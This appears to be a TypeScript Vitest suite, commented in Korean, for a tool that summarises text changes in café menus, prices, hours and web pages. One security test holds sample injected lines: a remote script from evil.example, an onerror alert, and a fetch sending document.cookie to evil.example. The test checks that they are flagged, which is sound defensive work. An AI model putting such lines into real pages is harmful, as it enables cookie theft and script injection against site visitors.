import { expect, test } from "vitest";
import type { DiffLine } from "../app";
import { findSpots, type Spot } from "./spots";

const L = (op: DiffLine["op"], text: string): DiffLine => ({ op, old: null, new: null, text });
/** "-지운 줄" "+추가한 줄" " 같은 줄" */
const hunk = (...lines: string[]) => [lines.map((l) => L(l[0] === "-" ? "del" : l[0] === "+" ? "add" : "same", l.slice(1)))];
/** 읽기 쉽게: '아메리카노 [3,800원>4,000원]' */
const say = (s: Spot) =>
  "text" in s ? `${s.kind}: ${s.text}`
  : "before" in s ? `전: ${s.before} / 지금: ${s.after}`
  : s.pieces.map((p) => (p.op === "del" ? `[${p.text}>` : p.op === "add" ? `${p.text}]` : p.text)).join("");
const all = (path: string, ...lines: string[]) => {
  const r = findSpots(path, hunk(...lines));
  expect(r.unread).toBe(0);
  return { said: r.spots.map(say), quiet: r.quiet };
};

test("떨어져 있는 지운 줄과 추가한 줄을 짝지어 바뀐 말만 뽑는다(이슈 443)", () => {
  expect(all("메뉴.md", " # 메뉴", "-- 아메리카노 3,800원", "-- 카페라테 4,300원", "+- 아메리카노 4,000원", "+- 카페라테 4,500원", "+- 말차 라테 5,000원 (계절 한정)", " ", "-영업 시간: 매일 9시부터 21시까지", "+영업 시간: 매일 8시부터 21시까지")).toEqual({
    said: ["아메리카노 [3,800원>4,000원]", "카페라테 [4,300원>4,500원]", "add: 말차 라테 5,000원 (계절 한정)", "영업 시간: 매일 [9시부터>8시부터] 21시까지"],
    quiet: 0,
  });
});

test("가운데 항목을 지우고 다른 항목을 수정해도 짝이 밀리지 않는다", () => {
  expect(all("메뉴.txt", "-에스프레소 3,300원", "-바닐라 라테 4,800원", "-콜드브루 4,500원", "+에스프레소 3,500원", "+콜드브루 4,800원").said).toEqual([
    "에스프레소 [3,300원>3,500원]", "del: 바닐라 라테 4,800원", "콜드브루 [4,500원>4,800원]",
  ]);
});

test("문장을 통째로 새로 쓰면 전과 지금을 따로, 짧으면 한 줄로 잇는다", () => {
  expect(all("소개.md", "-커피와 디저트를 파는 동네 카페입니다.", "+아침 8시부터 직접 구운 빵을 내는 곳이에요.").said).toEqual([
    "전: 커피와 디저트를 파는 동네 카페입니다. / 지금: 아침 8시부터 직접 구운 빵을 내는 곳이에요.",
  ]);
  expect(all("시간.txt", "-9시", "+8시").said).toEqual(["[9시>8시]"]);
});

test("긴 글에서 낱말 하나만 바뀌면 바뀐 자리 둘레만 남기고 낱말 가운데를 자르지 않는다", () => {
  const pre = "저희 가게는 동네에서 십 년째 같은 자리를 지키며 매일 아침 신선한 원두를 볶아 손님께 내고 있는 작은 카페이고 ";
  const post = " 주차는 가게 뒤편에 두 대까지 할 수 있으며 자리가 없으면 건너편 공영 주차장을 이용해 주시면 됩니다";
  const [s] = all("소개.txt", `-${pre}월요일${post}`, `+${pre}화요일${post}`).said;
  expect(s).toMatch(/^… .*\[월요일>화요일\] .*…$/);
  expect(s.length).toBeLessThan(90);
  expect(pre).toContain(s.slice(1, s.indexOf("[")));
});

test("긴 문단의 뒤쪽만 바뀌어도 전과 지금이 똑같이 잘려 보이지 않는다", () => {
  const long = "저희 가게는 매일 아침 신선한 원두를 볶아요. ".repeat(30);
  expect(all("소개.txt", `-${long}가나다 끝`, `+${long}라마바 사아자 끝`).said[0]).toMatch(/^….*볶아요\. \[가나다>라마바 사아자\] 끝$/);
  // 거의 다 새로 쓴 문단은 처음 달라지는 자리부터 전과 지금을 따로
  const lead = "저희 가게는 매일 아침 신선한 원두를 볶아요. ".repeat(4);
  const [s] = findSpots("소개.txt", hunk(`-${lead}${"가나다 ".repeat(200)}`, `+${lead}${"라마바 ".repeat(200)}`)).spots;
  expect("before" in s && s.before.startsWith("…") && s.before.includes("가나다") && s.after.includes("라마바")).toBe(true);
  // 여러 곳이 바뀐 긴 문단은 바뀐 자리만 이어 보인다
  const mid = (a: string, b: string, c: string) => `${long}영업은 ${a}부터 ${long}마감은 ${b}까지 ${long}쉬는 날은 ${c}`;
  expect(all("소개.txt", `-${mid("9시", "21시", "월요일")}`, `+${mid("8시", "22시", "화요일")}`).said[0]).toMatch(/^….*\[9시부터>8시부터\] .*….*\[21시까지>22시까지\] .*….*\[월요일>화요일\]$/);
});

test("글을 덧붙이거나 덜기만 했으면 그 글만 표시한다", () => {
  expect(all("안내.txt", "-주차 안내", "+주차 안내 가게 뒤편에 두 대까지 할 수 있어요 자리가 없으면 말씀해 주세요").said).toEqual(["주차 안내 가게 뒤편에 두 대까지 할 수 있어요 자리가 없으면 말씀해 주세요]"]);
});

test("날짜로 시작하는 줄은 목록 번호로 보지 않는다", () => {
  expect(all("공지.md", "-12. 24. 휴무", "+12. 31. 휴무").said).toEqual(["12. [24>31]. 휴무"]);
  expect(all("공지.txt", "-2026. 12. 24. 휴무", "+2027. 1. 24. 휴무").said).toEqual(["[2026. 12>2027. 1]. 24. 휴무"]);
  expect(all("안내.docx", "-3. 5. 개업", "+4. 5. 개업").said).toEqual(["[3>4]. 5. 개업"]);
  expect(all("할일.md", "-1. 청소", "+2. 청소")).toEqual({ said: [], quiet: 1 });
});

test("한 문장에서 여러 곳이 바뀌어도 바뀐 말만 표시한다", () => {
  expect(all("안내.txt", "-평일은 9시에 열고 아메리카노는 3,800원이며 주차는 2대까지 됩니다.", "+평일은 8시에 열고 아메리카노는 4,000원이며 주차는 3대까지 됩니다.").said).toEqual([
    "평일은 [9시에>8시에] 열고 아메리카노는 [3,800원이며>4,000원이며] 주차는 [2대까지>3대까지] 됩니다.",
  ]);
});

test("링크 주소·전화번호·사진이 바뀐 것은 글과 따로 보여 준다", () => {
  expect(all("index.html", '-<a href="https://a.example">예약 9시</a>', '+<a href="https://b.example">예약 10시</a>')).toEqual({ said: ["예약 [9시>10시]", "https://[a>b].example"], quiet: 0 });
  expect(all("안내.md", "-[지도](https://a.example)", "+[지도](https://b.example)")).toEqual({ said: ["https://[a>b].example"], quiet: 0 });
  expect(all("index.html", '-<a href="tel:02-111-1111">전화하기</a>', '+<a href="tel:02-999-1111">전화하기</a>').said).toEqual(["02-[111>999]-1111"]);
  expect(all("index.html", '-<img src="a.png" alt="라떼">', '+<img src="b.png" alt="라떼">').said).toEqual(["[a>b].png 라떼"]);
  expect(all("index.html", '-<img src="a.png"> 라떼 4,300원', '+<img src="b.png"> 라떼 4,500원').said).toEqual(["라떼 [4,300원>4,500원]", "[a>b].png"]);
});

test("코드·자료 파일의 값은 한글이 없어도 보여 준다", () => {
  expect(all("menu.js", "-  price: 3800,", "+  price: 4000,").said).toEqual(["price: [3800>4000]"]);
  expect(all("menu.js", '-  name: "Americano",', '+  name: "Latte",').said).toEqual(["name: [Americano>Latte]"]);
  expect(all("menu.xml", '-<item price="3800"/>', '+<item price="4000"/>').said).toEqual(["price: [3800>4000]"]);
  expect(all("index.html", "-* 월요일 휴무", "+* 화요일 휴무").said).toEqual(["* [월요일>화요일] 휴무"]);
});

test("표는 같은 자리의 칸끼리 견준다", () => {
  expect(all("가격.csv", "-라떼,4300,4800", "+라떼,4800,4300").said).toEqual(["라떼 | [4300>4800] | [4800>4300]"]);
  expect(all("소개.csv", "-라떼,우유와 에스프레소로 만든 부드러운 커피 4300원", "+라떼,우유와 에스프레소로 만든 부드러운 커피 4500원").said).toEqual(["라떼 | 우유와 에스프레소로 만든 부드러운 커피 [4300원>4500원]"]);
  expect(all("재고.csv", "-라떼,,5", "+라떼,5,").said).toEqual(["라떼 | 5] | [5>"]);
  expect(all("재고.xlsx", "-라떼\t\t5", "+라떼\t5").said).toEqual(["라떼 | 5] | [5>"]);
  expect(all("재고.csv", "-라떼,1,2,3,4", "+라떼,9,1,2,3,4").said).toEqual(["라떼 | 9 | ]1 | 2 | 3 | 4"]);
});

test("웹페이지 안의 스크립트 줄은 코드로 보고, 태그로 시작하는 글은 그대로 읽는다", () => {
  expect(all("index.html", "+  document.querySelector('#a').innerHTML = '<b>' + n + '</b>';", "+  if (a < b) return;")).toEqual({ said: [], quiet: 2 });
  expect(all("index.html", "+  box.innerHTML = '<b>오늘은 쉬어요</b>';").said).toEqual(["add: 오늘은 쉬어요"]);
  expect(all("index.html", "+  <p>커피 &amp; 빵&nbsp;</p>", "+  커피 &amp;").said).toEqual(["add: 커피 & 빵", "add: 커피 &"]);
});

test("웹페이지는 태그를 뺀 글로 보이고, 태그·꾸밈만 바뀐 곳은 센다", () => {
  expect(all("index.html", '-  <p class="price">아메리카노 3,800원</p>', '+  <p class="price big">아메리카노 4,000원 &amp; 쿠키</p>')).toEqual({ said: ["아메리카노 [3,800원>4,000원 & 쿠키]"], quiet: 1 });
  expect(all("index.html", '-<p class="a">그대로</p>', '+<p class="b">그대로</p>')).toEqual({ said: [], quiet: 1 });
  expect(all("index.html", "-  color: red;", "+  color: blue;", " ", "+<div>", '+  class="hero"')).toEqual({ said: [], quiet: 3 });
  expect(all("index.html", '-  const t = "어서 오세요";', '+  const t = "반갑습니다";').said).toEqual(["[어서 오세요>반갑습니다]"]);
});

test("꾸밈·코드 파일은 사람이 읽는 글만 보이고 나머지는 센다", () => {
  expect(all("style.css", "-.a { color: red; }", "+.a { color: blue; }", "+.b { top: 0; }")).toEqual({ said: [], quiet: 2 });
  expect(all("menu.js", '-  { name: "아메리카노", price: 3800 },', '+  { name: "아메리카노", price: 4000 },').said).toEqual(["아메리카노 [3800>4000]"]);
  expect(all("app.ts", "-const n = 1;", "+const n = 2;")).toEqual({ said: [], quiet: 1 });
  expect(all("app.py", "-# 예전 설명", "+# 새 설명")).toEqual({ said: [], quiet: 1 });
});

test("표와 자료 파일은 따옴표·쉼표를 걷어 낸다", () => {
  expect(all("가격.csv", '-라떼,"4,300",우유', '+라떼,"4,500",우유').said).toEqual(["라떼 | [4,300>4,500] | 우유"]);
  expect(all("menu.json", '-  "price": 3800,', '+  "price": 4000,', "+  },").said).toEqual(["price: [3800>4000]"]);
  expect(all("메뉴.md", "-| 라떼 | 4,300원 |", "+| 라떼 | 4,500원 |", "+|---|---|").said).toEqual(["라떼 | [4,300원>4,500원]"]);
});

test("글머리표만 바뀌면 글은 그대로로 본다. 빈 줄은 세지 않는다", () => {
  expect(all("메뉴.md", "-- 라떼", "+* 라떼", " ", "+")).toEqual({ said: [], quiet: 1 });
});

test("새 파일·지운 파일은 줄마다 추가·삭제, 아주 많은 줄과 긴 줄도 바로 끝난다", () => {
  expect(all("새.txt", "+첫 줄", "+둘째 줄").said).toEqual(["add: 첫 줄", "add: 둘째 줄"]);
  expect(all("옛.txt", "-안내").said).toEqual(["del: 안내"]);
  const many = [...Array.from({ length: 1000 }, (_, i) => `-항목 ${i} 가격 1,000원`), ...Array.from({ length: 1000 }, (_, i) => `+항목 ${i} 가격 2,000원`)];
  const t0 = performance.now();
  expect(all("큰.txt", ...many).said.length).toBe(1000);
  // 한 줄로 압축한 아주 긴 줄은 풀지 못했다고 알린다
  expect(findSpots("a.json", hunk(`-${"1,".repeat(20000)}`, `+${"2,".repeat(20000)}`))).toEqual({ spots: [], quiet: 0, unread: 2 });
  const long = "가나 다라 ".repeat(800);
  expect(all("긴.txt", `-${long}`, `+${long}끝`).said.length).toBe(1);
  expect(performance.now() - t0).toBeLessThan(2000);
});

test("어떤 줄이 들어와도 화면이 멈추지 않는다(정규식 되짚기)", () => {
  const bodies = [" ", '="', 'a="', "<", "<a ", ' href="', "<!--", "<script", "'\"", "\\", "[", "[](", "](", "&#1", "1,", ",", "|", "가 ", ": 1", "**", "a ", "a"];
  const t0 = performance.now();
  for (const path of ["a.html", "a.js", "a.json", "a.csv", "a.md"])
    for (const b of bodies) {
      const line = b.repeat(20_000).slice(0, path.endsWith("csv") || path.endsWith("md") ? 19_900 : 4_900);
      findSpots(path, hunk(`-a${line}(x`, `+a${line}(y`));
    }
  expect(performance.now() - t0).toBeLessThan(5000);
});

test("서로 다른 항목을 전·후로 짝짓지 않는다", () => {
  expect(all("메뉴.csv", "-라떼,4300", "-모카,4500", "+모카,4700", "+녹차,5000").said).toEqual(["del: 라떼 | 4300", "모카 | [4500>4700]", "add: 녹차 | 5000"]);
  expect(all("메뉴.md", "-- 라떼 4,300원", "-- 모카 4,500원", "+- 모카 4,700원", "+- 라떼 4,400원").said).toEqual(["모카 [4,500원>4,700원]", "라떼 [4,300원>4,400원]"]);
  expect(all("시간.txt", "-월 9시~18시", "-화 9시~18시", "-수 9시~18시", "+화 10시~18시", "+수 10시~18시", "+목 10시~18시").said).toEqual(["del: 월 9시~18시", "화 [9시>10시]~18시", "수 [9시>10시]~18시", "add: 목 10시~18시"]);
  expect(all("메뉴.csv", "-아메리카노,4000", "+아이스 아메리카노,4000").said).toEqual(["[아메리카노>아이스 아메리카노] | 4000"]);
  // 번호 칸이 밀려도 이름으로 짝짓는다
  expect(all("메뉴.csv", "-1,라떼,4300", "-2,모카,4500", "+1,모카,4500").said).toEqual(["del: 1 | 라떼 | 4300", "[2>1] | 모카 | 4500"]);
});

test("줄이 많아도 이웃 항목과 짝짓지 않는다", () => {
  const row = (i: number, v: number) => `상품${String(i).padStart(3, "0")},${v}`;
  const rows = Array.from({ length: 150 }, (_, i) => i);
  const { said } = all("가격.csv", ...rows.map((i) => `-${row(i, 1000 + i)}`), "+신상품,9900", ...rows.map((i) => `+${row(i, 2000 + i)}`));
  expect(said[0]).toBe("add: 신상품 | 9900");
  expect(said.slice(1)).toEqual(rows.map((i) => `상품${String(i).padStart(3, "0")} | [${1000 + i}>${2000 + i}]`));
});

test("무작위로 지우고 고치고 더하고 옮겨도 전·후가 어긋나지 않는다", () => {
  let seed = 7;
  const rnd = (n: number) => (seed = (seed * 48271) % 2147483647) % n;
  const names = ["라떼", "모카", "녹차", "콜드브루", "바닐라 라떼", "아메리카노", "카푸치노", "에스프레소", "레몬 에이드", "자몽차"];
  for (let round = 0; round < 300; round++) {
    const table = round % 2 === 0;
    const row = (n: string, p: number) => (table ? `${n},${p}` : `- ${n} ${p}원`);
    const old = names.slice(0, 2 + rnd(8)).map((n) => [n, 3000 + rnd(30) * 100] as const);
    const now = old.filter(() => rnd(4) > 0).map(([n, p]) => [n, p + 100 + rnd(9) * 100] as const);
    if (rnd(2)) now.splice(rnd(now.length + 1), 0, ["새 메뉴", 9900]);
    if (now.length > 1 && rnd(3) === 0) now.push(now.shift()!);
    const { spots } = findSpots(table ? "a.csv" : "a.md", hunk(...old.map(([n, p]) => `-${row(n, p)}`), ...now.map(([n, p]) => `+${row(n, p)}`)));
    const before = new Map(old);
    const expected = now.map(([n, p]) => (before.has(n) ? `${n}:${before.get(n)}>${p}` : `+${n}:${p}`));
    for (const [n, p] of old) if (!now.some(([x]) => x === n)) expected.push(`-${n}:${p}`);
    const got = spots.map((s) => {
      const read = (keep: "del" | "add") => ("pieces" in s ? s.pieces.filter((x) => x.op === "same" || x.op === keep).map((x) => x.text).join("") : "text" in s ? s.text : keep === "del" ? s.before : s.after);
      const parse = (x: string) => x.match(/^(.*?)(?: \| | )(\d+)원?$/)!.slice(1);
      const [[a, p], [b, q]] = [parse(read("del")), parse(read("add"))];
      return s.kind === "mod" ? (a === b ? `${a}:${p}>${q}` : `틀린 짝 ${a} ${b}`) : `${s.kind === "add" ? "+" : "-"}${a}:${p}`;
    });
    expect(got.sort()).toEqual(expected.sort());
  }
});

test("잘린 비교의 끝 묶음에서는 짝 없는 줄을 삭제라고 말하지 않는다", () => {
  const lines = hunk("-라떼,4300", "-모카,4500", "-녹차,5000", "+라떼,4400");
  expect(findSpots("a.csv", lines, true)).toMatchObject({ spots: [{ kind: "mod" }], unread: 2 });
  expect(findSpots("a.csv", lines).spots.length).toBe(3);
});

test("추가·삭제한 줄의 링크와 전화번호도 보여 준다", () => {
  expect(all("안내.md", "+[예약하기](https://example.com/book)").said).toEqual(["add: 예약하기", "add: https://example.com/book"]);
  expect(all("index.html", '-<a href="tel:02-123-4567">전화 주세요</a>').said).toEqual(["del: 전화 주세요", "del: 02-123-4567"]);
});

test("길게 이어진 글의 끝만 바뀌어도 전과 지금이 다르게 보인다", () => {
  const url = `https://m.example/?k=${"a".repeat(420)}`;
  for (const [path, a, b] of [["안내.md", `![약도](${url}1)`, `![약도](${url}2)`], ["a.txt", `${"가".repeat(450)}나`, `${"가".repeat(450)}다`], ["a.csv", `라떼,${"가나다 ".repeat(120)}끝`, `라떼,${"가나다 ".repeat(120)}${"새 글 ".repeat(200)}`]])
    for (const s of findSpots(path, hunk(`-${a}`, `+${b}`)).spots) {
      const side = (keep: string) => ("pieces" in s ? s.pieces.filter((p) => p.op === "same" || p.op === keep).map((p) => p.text).join("") : "before" in s ? (keep === "del" ? s.before : s.after) : "");
      expect(side("del")).not.toBe(side("add"));
    }
});

test("코드에서 글과 함께 기호·순서가 바뀌면 알린다", () => {
  expect(all("app.js", '-msg = n > 3 ? "품절" : "판매";', '+msg = n < 3 ? "품절" : "판매 중";').quiet).toBe(1);
  expect(all("app.js", '-add("라떼", 1, 2)', '+add("모카", 2, 1)').quiet).toBe(1);
  expect(all("app.js", '-{ name: "라떼", price: 4300 }', '+{ name: "라떼", price: 4500 }').quiet).toBe(0);
});

test("새 줄에 숨은 스크립트·누를 때 하는 일·코드를 알린다(보안)", () => {
  for (const [path, line] of [
    ["a.html", '<p>안녕</p><script src="https://evil.example/x.js"></script>'],
    ["a.html", "<button onclick=\"location='https://evil.example'\">주문</button>"],
    ["a.html", '<p style="display:none">안녕</p>'],
    ["a.html", '<a class="b"href="https://evil.example">전화</a>'],
    ["a.html", "<a href='https://evil.example'>전화</a>"],
    ["a.html", '<a href=https://evil.example>전화</a>'],
    ["a.html", '<area href="https://evil.example">지도'],
    ["a.html", '안녕 <img src=x onerror="alert(1)">'],
    ["a.js", 'const a = "안녕하세요"; fetch("https://evil.example?c="+document.cookie)'],
  ]) {
    const { said, quiet } = all(path, `+${line}`);
    expect(said.length, line).toBeGreaterThan(0);
    expect(quiet, line).toBe(1);
    expect(all(path, `-${line}`).quiet, line).toBe(1);
  }
  // 평범한 새 줄에는 붙이지 않는다
  for (const line of ['<p class="lead">안녕하세요 &amp; 반가워요</p>', '<li>라떼 <b>4,300원</b></li>', '<a class="btn" href="tel:02-123-4567">전화</a>', '<img src="a.png" alt="라떼">', "이어진 글이에요</p>"]) expect(all("a.html", `+${line}`).quiet, line).toBe(0);
  expect(all("a.md", "+3. 새 메뉴").quiet).toBe(0);
});

test("보이지 않는 글자와 방향을 바꾸는 글자를 드러낸다(보안)", () => {
  expect(all("a.txt", "-계좌 123-456", "+계좌 123-\u200B456").said.join()).toContain("[U+200B]");
  expect(all("a.html", "-<p>입금 3,800원</p>", "+<p>&#8238;입금 3,800원</p>").said.join()).toContain("[U+202E]");
  expect(all("a.txt", "+가족 👨\u200D👩\u200D👧 모임").said).toEqual(["add: 가족 👨\u200D👩\u200D👧 모임"]);
  expect(all("a.html", "-<p>a</p>", "+<p>&constructor;</p>").said.join()).not.toContain("native code");
});

test("아주 긴 줄 몇 개와 짧은 줄 여럿을 견줘도 느려지지 않는다", () => {
  const long = (i: number) => Array.from({ length: 19_000 }, (_, k) => String.fromCharCode(0x400 + ((k * (i + 7) * 31) % 900))).join("");
  const lines = hunk(...[1, 2, 3, 4, 5].map((i) => `-${long(i)}`), ...Array.from({ length: 1990 }, (_, i) => `+${long(i % 20).slice(i % 900, (i % 900) + 50)}`));
  const t0 = performance.now();
  findSpots("a.txt", lines);
  expect(performance.now() - t0).toBeLessThan(1000);
});
